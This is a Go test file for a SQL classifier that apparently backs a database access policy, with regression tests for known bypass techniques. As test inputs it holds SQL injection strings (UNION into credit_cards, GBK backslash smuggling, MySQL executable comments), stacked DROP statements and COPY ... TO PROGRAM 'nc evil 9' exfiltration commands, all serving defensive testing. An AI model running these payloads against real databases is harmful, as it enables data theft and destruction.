package sqlmeta

import (
	"reflect"
	"testing"
)

func my(sql string) Metadata { return Classify(sql, DialectMySQL, 0, false) }
func pg(sql string) Metadata { return Classify(sql, DialectPostgres, 0, false) }

func TestClassifyBasic(t *testing.T) {
	tests := []struct {
		name      string
		sql       string
		wantOp    string
		wantCat   string
		wantTbls  []string
		wantWhere bool
	}{
		{"simple select", "SELECT * FROM orders", "SELECT", CatSelect, []string{"orders"}, false},
		{"select join", "SELECT o.id FROM orders o JOIN users u ON o.uid=u.id", "SELECT", CatSelect, []string{"orders", "users"}, false},
		{"select where", "select id from orders where id = 5", "SELECT", CatSelect, []string{"orders"}, true},
		{"insert", "INSERT INTO orders (id) VALUES (1)", "INSERT", CatInsert, []string{"orders"}, false},
		{"insert on dup key update col", "INSERT INTO orders VALUES (1,2) ON DUPLICATE KEY UPDATE total=2", "INSERT", CatInsert, []string{"orders"}, false},
		{"pg upsert do update set col", "INSERT INTO orders VALUES (1) ON CONFLICT (id) DO UPDATE SET total=1", "INSERT", CatInsert, []string{"orders"}, false},
		{"update where", "UPDATE accounts SET x=1 WHERE id=2", "UPDATE", CatUpdate, []string{"accounts"}, true},
		{"update low_priority", "UPDATE LOW_PRIORITY orders SET x=1 WHERE id=1", "UPDATE", CatUpdate, []string{"orders"}, true},
		{"delete no where", "DELETE FROM sessions", "DELETE", CatDelete, []string{"sessions"}, false},
		{"delete where", "DELETE FROM sessions WHERE id=1", "DELETE", CatDelete, []string{"sessions"}, true},
		{"drop table", "DROP TABLE credit_cards", "DROP", CatDDL, []string{"credit_cards"}, false},
		{"drop if exists", "DROP TABLE IF EXISTS credit_cards", "DROP", CatDDL, []string{"credit_cards"}, false},
		{"truncate", "TRUNCATE orders", "TRUNCATE", CatDDL, []string{"orders"}, false},
		{"truncate table", "TRUNCATE TABLE orders", "TRUNCATE", CatDDL, []string{"orders"}, false},
		{"alter", "ALTER TABLE users ADD COLUMN x int", "ALTER", CatDDL, []string{"users"}, false},
		{"create", "CREATE TABLE foo (id int)", "CREATE", CatDDL, []string{"foo"}, false},
		{"begin", "BEGIN", "BEGIN", CatTCL, nil, false},
		{"commit", "COMMIT", "COMMIT", CatTCL, nil, false},
		{"schema qualified", "SELECT * FROM shop.orders", "SELECT", CatSelect, []string{"shop.orders"}, false},
		{"backtick", "SELECT * FROM `orders`", "SELECT", CatSelect, []string{"orders"}, false},
		{"leading line comment", "-- audit\nSELECT * FROM orders", "SELECT", CatSelect, []string{"orders"}, false},
		{"leading block comment", "/* hint */ SELECT * FROM orders", "SELECT", CatSelect, []string{"orders"}, false},
		{"where inside string", "INSERT INTO logs VALUES ('where am i')", "INSERT", CatInsert, []string{"logs"}, false},
		{"comment marker in string", "SELECT '--not a comment' FROM orders", "SELECT", CatSelect, []string{"orders"}, false},
		{"show is other", "SHOW TABLES", "SHOW", CatOther, nil, false},
		{"lowercase mixed ws", "  \n select  1  ", "SELECT", CatSelect, nil, false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			m := my(tt.sql)
			if m.Operation != tt.wantOp || m.Category != tt.wantCat || m.HasWhere != tt.wantWhere {
				t.Errorf("got op=%s cat=%s where=%v; want op=%s cat=%s where=%v",
					m.Operation, m.Category, m.HasWhere, tt.wantOp, tt.wantCat, tt.wantWhere)
			}
			if !reflect.DeepEqual(m.Tables, tt.wantTbls) {
				t.Errorf("tables = %v, want %v", m.Tables, tt.wantTbls)
			}
		})
	}
}

// --- Regression tests for the confirmed edge-case bypasses ---

func hasTable(m Metadata, name string) bool {
	for _, t := range m.Tables {
		if t == name {
			return true
		}
	}
	return false
}

func TestBypass_MultiStatement(t *testing.T) { // B1, B3
	got := Analyze("SELECT 1; DROP TABLE credit_cards", DialectMySQL, 0, false)
	if len(got) != 2 {
		t.Fatalf("want 2 statements, got %d: %+v", len(got), got)
	}
	if got[0].Operation != "SELECT" {
		t.Errorf("stmt0 op=%s", got[0].Operation)
	}
	if got[1].Operation != "DROP" || !hasTable(got[1], "credit_cards") {
		t.Errorf("stmt1 = %+v; want DROP on credit_cards", got[1])
	}
	// Leading semicolon (B3): empty first statement dropped, DROP surfaced.
	got = Analyze(";DROP TABLE orders", DialectPostgres, 0, false)
	if len(got) != 1 || got[0].Operation != "DROP" {
		t.Fatalf("leading semicolon: got %+v", got)
	}
}

func TestBypass_CTE(t *testing.T) { // B2, M2
	m := pg("WITH t AS (SELECT 1) DELETE FROM orders")
	if m.Operation != "DELETE" || m.Category != CatDelete || m.HasWhere {
		t.Errorf("CTE DELETE misclassified: %+v", m)
	}
	if !hasTable(m, "orders") || hasTable(m, "t") {
		t.Errorf("CTE tables wrong: %+v", m.Tables)
	}
	// CTE name shadowing a real table must not be reported as a table (M2).
	m = pg("WITH credit_cards AS (SELECT 1 x) SELECT x FROM credit_cards")
	if hasTable(m, "credit_cards") {
		t.Errorf("CTE name wrongly reported as table: %+v", m.Tables)
	}
}

func TestBypass_ExplainAndPrepare(t *testing.T) { // B4, B5
	if m := pg("EXPLAIN ANALYZE DELETE FROM orders"); m.Operation != "DELETE" {
		t.Errorf("EXPLAIN ANALYZE: op=%s, want DELETE", m.Operation)
	}
	if m := my("PREPARE s FROM 'DROP TABLE orders'"); m.Operation != "DROP" || !hasTable(m, "orders") {
		t.Errorf("MySQL PREPARE FROM string: %+v", m)
	}
	if m := pg("PREPARE s AS DELETE FROM orders"); m.Operation != "DELETE" {
		t.Errorf("PG PREPARE AS: op=%s, want DELETE", m.Operation)
	}
}

func TestBypass_ExecutableComment(t *testing.T) { // B6
	m := my("/*!40000 DROP TABLE orders */")
	if m.Operation != "DROP" || !hasTable(m, "orders") {
		t.Errorf("MySQL executable comment not classified: %+v", m)
	}
	// Ordinary comment stays ignored.
	if m := my("/* DROP TABLE orders */ SELECT 1"); m.Operation != "SELECT" {
		t.Errorf("ordinary comment leaked: %+v", m)
	}
}

func TestBypass_HasWhereScoping(t *testing.T) { // B7, B11, B12, B13
	// Sibling statement WHERE must not mask an unbounded DELETE.
	got := Analyze("DELETE FROM orders; SELECT 1 WHERE true", DialectPostgres, 0, false)
	if len(got) != 2 || got[0].HasWhere {
		t.Errorf("sibling WHERE masked DELETE: %+v", got)
	}
	// Subquery WHERE is not an outer WHERE.
	if m := pg("UPDATE orders SET x=(SELECT y FROM z WHERE 1=1)"); m.HasWhere {
		t.Errorf("subquery WHERE counted as outer: %+v", m)
	}
	// MySQL backslash-escaped quote keeps 'where' inside the string.
	if m := my(`UPDATE accounts SET note='foo\' where'`); m.HasWhere {
		t.Errorf("backslash-escaped quote leaked WHERE: %+v", m)
	}
	// Postgres dollar-quoted body is a string, not clause text.
	if m := pg("UPDATE t SET note=$$ hi where $$"); m.HasWhere {
		t.Errorf("dollar-quoted WHERE leaked: %+v", m)
	}
}

func TestBypass_TableExtraction(t *testing.T) { // B8, B9, B10, H1, H2, L1, subquery
	cases := []struct {
		name string
		m    Metadata
		want string // table that must be present
	}{
		{"comma from list", pg("SELECT * FROM public_data, credit_cards WHERE id=1"), "credit_cards"},
		{"comma update targets", my("UPDATE t1, credit_cards SET t1.x=1 WHERE 1=1"), "credit_cards"},
		{"delete using", pg("DELETE FROM logs USING credit_cards WHERE logs.cid=credit_cards.id"), "credit_cards"},
		{"table form", pg("TABLE credit_cards"), "credit_cards"},
		{"subquery table", pg("SELECT * FROM (SELECT * FROM credit_cards) x"), "credit_cards"},
		{"join table", pg("SELECT * FROM orders o JOIN credit_cards c ON o.id=c.oid"), "credit_cards"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if !hasTable(c.m, c.want) {
				t.Errorf("table %q missing: %+v", c.want, c.m.Tables)
			}
		})
	}
	// Quoted identifiers with spaces preserved whole.
	if m := pg(`SELECT * FROM "my schema"."my table"`); !hasTable(m, "my schema.my table") {
		t.Errorf("quoted spaced identifier: %+v", m.Tables)
	}
	if m := my("SELECT * FROM `weird name`"); !hasTable(m, "weird name") {
		t.Errorf("backtick spaced identifier: %+v", m.Tables)
	}
	// Table-valued function is not a table (L1).
	if m := pg("SELECT * FROM generate_series(1,10)"); len(m.Tables) != 0 {
		t.Errorf("TVF wrongly treated as table: %+v", m.Tables)
	}
}

// --- Round 2 regression tests (additional query-shape bypasses) ---

func anyDeniesTable(metas []Metadata, table string) bool {
	for _, m := range metas {
		if hasTable(m, table) {
			return true
		}
	}
	return false
}
func anyOp(metas []Metadata, op string) bool {
	for _, m := range metas {
		if m.Operation == op {
			return true
		}
	}
	return false
}
func anyUnboundedWrite(metas []Metadata, op string) bool {
	for _, m := range metas {
		if m.Operation == op && !m.HasWhere {
			return true
		}
	}
	return false
}

func TestR2_DataModifyingCTE(t *testing.T) {
	// UPDATE body: total bypass previously (op=SELECT, no tables).
	got := Analyze("WITH t AS (UPDATE credit_cards SET pan='x' RETURNING *) SELECT * FROM t", DialectPostgres, 0, false)
	if !anyOp(got, "UPDATE") {
		t.Errorf("CTE UPDATE body not elevated to UPDATE: %+v", got)
	}
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("CTE UPDATE target table not extracted: %+v", got)
	}
	// DELETE body: op-rule bypass previously.
	got = Analyze("WITH t AS (DELETE FROM credit_cards RETURNING *) SELECT * FROM t", DialectPostgres, 0, false)
	if !anyOp(got, "DELETE") || !anyDeniesTable(got, "credit_cards") {
		t.Errorf("CTE DELETE body not elevated: %+v", got)
	}
}

func TestR2_MySQLSqlModeFailClosed(t *testing.T) {
	// NO_BACKSLASH_ESCAPES: string may terminate early on the server, exposing
	// the UNION into credit_cards. Union-of-lexings must surface credit_cards.
	got := Analyze(`SELECT id FROM users WHERE name='\' UNION SELECT pan FROM credit_cards-- '`, DialectMySQL, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("backslash over-consume hid credit_cards: %+v", got)
	}
	// ANSI_QUOTES: double-quote identifier boundary differs.
	got = Analyze(`SELECT id FROM users WHERE note="\" UNION SELECT pan FROM credit_cards-- "`, DialectMySQL, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("ANSI_QUOTES over-consume hid credit_cards: %+v", got)
	}
}

func TestR2_MySQLDashComment(t *testing.T) {
	// "--" without trailing whitespace is NOT a comment in MySQL.
	got := Analyze("SELECT 1--+(SELECT pan FROM credit_cards LIMIT 1)", DialectMySQL, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("--+ treated as comment, hid credit_cards: %+v", got)
	}
	// A real "-- " comment is still honored.
	if got := Analyze("SELECT 1 -- DROP TABLE orders", DialectMySQL, 0, false); anyOp(got, "DROP") {
		t.Errorf("real -- comment leaked: %+v", got)
	}
}

func TestR2_VersionedExecComment(t *testing.T) {
	// The gated body may be ignored by the server → unbounded DELETE must win.
	got := Analyze("DELETE FROM credit_cards /*!99999 WHERE account_id < 0 */", DialectMySQL, 0, false)
	if !anyUnboundedWrite(got, "DELETE") {
		t.Errorf("versioned-comment fake WHERE masked unbounded DELETE: %+v", got)
	}
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("credit_cards not extracted: %+v", got)
	}
}

func TestR2_CopyExfil(t *testing.T) {
	cases := []string{
		"COPY credit_cards TO '/tmp/out.csv'",
		"COPY credit_cards (a,b) TO '/tmp/x'",
		"COPY credit_cards TO PROGRAM 'nc evil 9'",
		"COPY credit_cards FROM PROGRAM 'curl x'",
		"COPY credit_cards FROM STDIN",
	}
	for _, sql := range cases {
		if got := Analyze(sql, DialectPostgres, 0, false); !anyDeniesTable(got, "credit_cards") {
			t.Errorf("COPY hid credit_cards for %q: %+v", sql, got)
		}
	}
}

func TestR2_LoadDataIntoTable(t *testing.T) {
	got := Analyze("LOAD DATA INFILE '/tmp/x' INTO TABLE credit_cards", DialectMySQL, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("LOAD DATA INTO TABLE hid credit_cards: %+v", got)
	}
	// The keyword TABLE must not be captured as a table.
	for _, m := range got {
		if hasTable(m, "TABLE") {
			t.Errorf("keyword TABLE captured as table: %+v", m.Tables)
		}
	}
}

func TestR2_TVFArgumentSubquery(t *testing.T) {
	got := Analyze("SELECT * FROM generate_series(1,(SELECT count(*) FROM credit_cards))", DialectPostgres, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("TVF argument subquery hid credit_cards: %+v", got)
	}
	// The function name itself is still not a table.
	got = Analyze("SELECT * FROM generate_series(1,10)", DialectPostgres, 0, false)
	for _, m := range got {
		if hasTable(m, "generate_series") {
			t.Errorf("TVF name captured as table: %+v", m.Tables)
		}
	}
}

func TestR2_HandlerAndMergeAndCopyOps(t *testing.T) {
	// HANDLER direct read: table must be extracted.
	if got := Analyze("HANDLER credit_cards OPEN", DialectMySQL, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("HANDLER hid credit_cards: %+v", got)
	}
	// MERGE row-mutation: mapped to a write category and tables extracted.
	got := Analyze("MERGE INTO credit_cards t USING staging s ON t.id=s.id WHEN MATCHED THEN DELETE", DialectPostgres, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("MERGE hid credit_cards: %+v", got)
	}
	if got[0].Category != CatUpdate {
		t.Errorf("MERGE category = %s, want write (%s)", got[0].Category, CatUpdate)
	}
	// GRANT ... ON <table> (MySQL form, no TABLE keyword).
	if got := Analyze("GRANT ALL PRIVILEGES ON credit_cards TO 'x'@'%'", DialectMySQL, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("GRANT ON hid credit_cards: %+v", got)
	}
	// LOCK TABLES / VACUUM.
	if got := Analyze("LOCK TABLES credit_cards WRITE", DialectMySQL, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("LOCK TABLES hid credit_cards: %+v", got)
	}
	if got := Analyze("VACUUM FULL credit_cards", DialectPostgres, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("VACUUM hid credit_cards: %+v", got)
	}
}

func TestR2_PostgresDOBlock(t *testing.T) {
	got := Analyze("DO $$BEGIN DELETE FROM credit_cards; END$$", DialectPostgres, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("DO block body not analyzed: %+v", got)
	}
	// The PL/pgSQL BEGIN..END wrapper must be stripped so the inner statement's
	// real verb is classified (else a DROP inside a DO block evades deny_ddl).
	got = Analyze("DO $$BEGIN DROP TABLE orders; END$$", DialectPostgres, 0, false)
	if !anyOp(got, "DROP") {
		t.Errorf("DO block inner DROP not classified as DROP: %+v", got)
	}
}

func TestR2_UnionAndCrossTable(t *testing.T) {
	if got := Analyze("SELECT a FROM public_data UNION SELECT pan FROM credit_cards", DialectPostgres, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("UNION hid credit_cards: %+v", got)
	}
	if got := Analyze("INSERT INTO archive SELECT * FROM credit_cards", DialectPostgres, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("INSERT..SELECT hid credit_cards: %+v", got)
	}
	if got := Analyze("SELECT * FROM orders WHERE x IN (SELECT id FROM credit_cards)", DialectPostgres, 0, false); !anyDeniesTable(got, "credit_cards") {
		t.Errorf("WHERE-subquery hid credit_cards: %+v", got)
	}
}

// TestR2_CallExecuteMatchable documents #6: stored-program/prepared bodies are
// opaque, but CALL/EXECUTE classify to their own operation so a rule can deny
// them, and PREPARE is enforced on the statement text at prepare time.
func TestR2_CallExecuteMatchable(t *testing.T) {
	if m := pg("CALL purge_orders()"); m.Operation != "CALL" {
		t.Errorf("CALL operation = %q, want CALL (rule-matchable)", m.Operation)
	}
	if m := pg("EXECUTE stmt(1,2)"); m.Operation != "EXECUTE" {
		t.Errorf("EXECUTE operation = %q, want EXECUTE (rule-matchable)", m.Operation)
	}
	// Prepared statement text is classified/enforced at PREPARE time.
	if m := pg("PREPARE s AS DELETE FROM credit_cards WHERE id=$1"); !hasTable(m, "credit_cards") {
		t.Errorf("PREPARE not enforced on inner SQL: %+v", m)
	}
}

// TestR2_GBKBackslashSmuggling documents #8: the multibyte-charset backslash
// trick (a byte 0x5c that is a trailing byte of a multibyte char, not an escape)
// cannot hide a table, because MySQL is lexed under both backslash on/off and
// the union surfaces the smuggled reference.
func TestR2_GBKBackslashSmuggling(t *testing.T) {
	got := Analyze("SELECT x FROM users WHERE name='\xbf\\' UNION SELECT pan FROM credit_cards-- '", DialectMySQL, 0, false)
	if !anyDeniesTable(got, "credit_cards") {
		t.Errorf("GBK backslash smuggling hid credit_cards: %+v", got)
	}
}

func TestNormalizeAndStripLiterals(t *testing.T) {
	if m := my("SELECT    *\n\tFROM   orders"); m.Query != "SELECT * FROM orders" {
		t.Errorf("normalize = %q", m.Query)
	}
	m := Classify("SELECT * FROM users WHERE ssn = '123-45-6789' AND age = 42", DialectPostgres, 0, true)
	if m.Query != "SELECT * FROM users WHERE ssn = ? AND age = ?" {
		t.Errorf("stripLiterals = %q", m.Query)
	}
	// Identifier digits and PG placeholders survive stripping.
	m = Classify("SELECT total FROM audit2024 WHERE id = $1 AND qty = 42", DialectPostgres, 0, true)
	if m.Query != "SELECT total FROM audit2024 WHERE id = $1 AND qty = ?" {
		t.Errorf("placeholder/identifier stripping = %q", m.Query)
	}
	if !hasTable(m, "audit2024") {
		t.Errorf("audit2024 table lost: %+v", m.Tables)
	}
	// Truncation to a byte budget.
	if m := Classify("SELECT * FROM orders WHERE name='aaaaaaaaaaaaaaaaaaaa'", DialectMySQL, 10, false); len(m.Query) != 10 {
		t.Errorf("truncate len = %d (%q)", len(m.Query), m.Query)
	}
}
